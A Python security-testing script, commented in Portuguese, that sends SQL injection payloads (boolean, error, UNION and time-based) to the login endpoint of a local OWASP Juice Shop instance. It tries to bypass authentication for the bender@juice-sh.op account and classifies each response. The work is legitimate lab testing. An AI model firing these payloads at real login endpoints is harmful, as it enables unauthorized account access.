#!/usr/bin/env python3
"""
Verificação Defensiva de Controle de Segurança — WSTG-INPV-05
Caso 3: Login Bender (http://localhost:3000/rest/user/login)
Objetivo: Testar a validação de entrada no endpoint de login tendo como alvo a conta
bender@juice-sh.op, cobrindo separadamente e rotulando cada uma das 4 categorias de
técnica de SQL Injection definidas pelo WSTG-INPV-05:
  1. Boolean-based
  2. Error-based
  3. UNION-based
  4. Time-based / Blind
Verifica se entradas malformadas causam bypass de autenticação específico para a conta
bender@juice-sh.op, bypass para outra conta, ou se são rejeitadas de forma controlada
sem vazamento de detalhes internos (erro 500, stack trace, mensagens SQL).
"""

import base64
import json
import time
import requests

BASE_URL = "http://localhost:3000"
LOGIN_URL = f"{BASE_URL}/rest/user/login"
TARGET_ACCOUNT = "bender@juice-sh.op"
TIMEOUT = 10

INTERNAL_LEAK_PATTERNS = [
    "sqlite_error",
    "sequelizedatabaseerror",
    "syntax error",
    "select * from",
    "stack",
    "at ",
    "sql",
]

WSTG_CATEGORIES = {
    "1. Boolean-based (WSTG-INPV-05)": [
        {
            "label": "Tautologia genérica (' OR 1=1--) sem especificar conta",
            "email": "' OR 1=1--",
            "password": "invalid",
        },
        {
            "label": "Alvo específico Bender com truncamento de comentário (--)",
            "email": "bender@juice-sh.op'--",
            "password": "invalid",
        },
        {
            "label": "Alvo específico Bender com condição booleana verdadeira (' AND '1'='1'--)",
            "email": "bender@juice-sh.op' AND '1'='1'--",
            "password": "invalid",
        },
        {
            "label": "Filtro explícito OR email='bender@juice-sh.op'--",
            "email": "' OR email='bender@juice-sh.op'--",
            "password": "invalid",
        },
        {
            "label": "Controle booleano falso para Bender (' AND '1'='2'--)",
            "email": "bender@juice-sh.op' AND '1'='2'--",
            "password": "invalid",
        },
    ],
    "2. Error-based (WSTG-INPV-05)": [
        {
            "label": "E-mail do Bender com aspas simples não fechada",
            "email": "bender@juice-sh.op'",
            "password": "invalid",
        },
        {
            "label": "E-mail do Bender com parênteses e aspas desbalanceados",
            "email": "bender@juice-sh.op'))\"",
            "password": "invalid",
        },
        {
            "label": "Subquery inválida vinculada ao e-mail do Bender",
            "email": "bender@juice-sh.op' AND (SELECT 1 FROM TabelaInexistente)--",
            "password": "invalid",
        },
    ],
    "3. UNION-based (WSTG-INPV-05)": [
        {
            "label": "UNION SELECT com contagem reduzida de colunas",
            "email": "bender@juice-sh.op' UNION SELECT 1,2,3--",
            "password": "invalid",
        },
        {
            "label": "UNION SELECT consultando Users para bender@juice-sh.op",
            "email": "' UNION SELECT * FROM Users WHERE email='bender@juice-sh.op'--",
            "password": "invalid",
        },
    ],
    "4. Time-based / Blind (WSTG-INPV-05)": [
        {
            "label": "Injeção de atraso SLEEP(3) no registro de Bender",
            "email": "bender@juice-sh.op' AND SLEEP(3)--",
            "password": "invalid",
        },
        {
            "label": "WAITFOR DELAY vinculada a bender@juice-sh.op",
            "email": "bender@juice-sh.op'; WAITFOR DELAY '0:0:3'--",
            "password": "invalid",
        },
        {
            "label": "Operação pesada RANDOMBLOB no SQLite para bender@juice-sh.op",
            "email": "bender@juice-sh.op' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(50000000/2))))--",
            "password": "invalid",
        },
    ],
}


def extract_authenticated_email(resp_json: dict) -> str:
    auth = resp_json.get("authentication", {})
    if auth.get("umail"):
        return auth["umail"]
    token = auth.get("token", "")
    parts = token.split(".")
    if len(parts) >= 2:
        try:
            padded = parts[1] + "=" * (-len(parts[1]) % 4)
            decoded = json.loads(base64.urlsafe_b64decode(padded).decode("utf-8"))
            return decoded.get("data", {}).get("email", "desconhecido")
        except Exception:
            pass
    return "desconhecido"


def find_leaks(body: str) -> list[str]:
    lower = body.lower()
    return [pat for pat in INTERNAL_LEAK_PATTERNS if pat in lower]


def run_wstg_login_bender():
    print("=" * 80)
    print("TESTE DE VERIFICAÇÃO DEFENSIVA — WSTG-INPV-05 (Caso 3: Login Bender)")
    print(f"Endpoint: {LOGIN_URL} | Conta-alvo: {TARGET_ACCOUNT}")
    print("=" * 80)

    summary = {}

    for category, cases in WSTG_CATEGORIES.items():
        print(f"\n--- Categoria: {category} ---")
        stats = {
            "total": len(cases),
            "bender_bypass": 0,
            "other_bypass": 0,
            "controlled_rejection": 0,
            "error_or_leak": 0,
            "time_delay": 0,
            "findings": [],
        }

        for case in cases:
            payload = {"email": case["email"], "password": case["password"]}
            t0 = time.time()
            try:
                resp = requests.post(LOGIN_URL, json=payload, timeout=TIMEOUT)
                elapsed = time.time() - t0
                status = resp.status_code
                body = resp.text
            except requests.RequestException as exc:
                elapsed = time.time() - t0
                stats["error_or_leak"] += 1
                stats["findings"].append(f"Exceção em '{case['label']}': {exc}")
                print(f"  • [{case['label']}] -> ERRO DE REDE: {exc}")
                continue

            leaks = find_leaks(body)
            if elapsed >= 2.5:
                stats["time_delay"] += 1

            if status == 200 and "authentication" in body.lower():
                auth_email = extract_authenticated_email(resp.json())
                if auth_email.lower() == TARGET_ACCOUNT.lower():
                    stats["bender_bypass"] += 1
                    verdict = f"FALHA CRÍTICA (HTTP 200 - Bypass confirmado para {auth_email!r})"
                    stats["findings"].append(
                        f"Bypass de autenticação como {auth_email!r} com payload {case['email']!r}"
                    )
                else:
                    stats["other_bypass"] += 1
                    verdict = (
                        f"FALHA DE VALIDAÇÃO (HTTP 200 - Autenticou como {auth_email!r}, "
                        f"não atingiu o alvo específico {TARGET_ACCOUNT!r})"
                    )
                    stats["findings"].append(
                        f"Bypass genérico autenticou como {auth_email!r} (payload {case['email']!r})"
                    )
            elif status >= 500 or leaks:
                stats["error_or_leak"] += 1
                verdict = f"FALHA DE TRATAMENTO (HTTP {status} com vazamento interno: {leaks})"
                stats["findings"].append(
                    f"Erro interno/vazamento HTTP {status} com payload {case['email']!r} (assinaturas={leaks})"
                )
            elif status in (400, 401, 403, 422):
                stats["controlled_rejection"] += 1
                verdict = f"OK (Rejeição controlada HTTP {status} sem vazamento)"
            else:
                verdict = f"Status inesperado HTTP {status}"

            print(f"  • [{case['label']}]")
            print(f"    Payload email: {case['email']!r}")
            print(f"    Status: HTTP {status} | Tempo: {elapsed:.3f}s | Resultado: {verdict}")

        summary[category] = stats

    print("\n" + "=" * 80)
    print("RELATÓRIO FINAL POR CATEGORIA (WSTG-INPV-05 — Login Bender)")
    print("=" * 80)
    for category, st in summary.items():
        vuln = st["bender_bypass"] > 0 or st["other_bypass"] > 0 or st["error_or_leak"] > 0
        badge = "VULNERÁVEL / FALHA DE CONTROLE" if vuln else "CONTROLE ADEQUADO"
        print(f"\n[{category}] -> {badge}")
        print(
            f"  Total: {st['total']} | Bypass Bender: {st['bender_bypass']} | "
            f"Bypass Outra Conta: {st['other_bypass']} | Rejeições Controladas (4xx): {st['controlled_rejection']} | "
            f"Erros 500/Vazamentos: {st['error_or_leak']} | Atrasos: {st['time_delay']}"
        )
        for f in st["findings"]:
            print(f"    - {f}")
    print("=" * 80)


if __name__ == "__main__":
    run_wstg_login_bender()
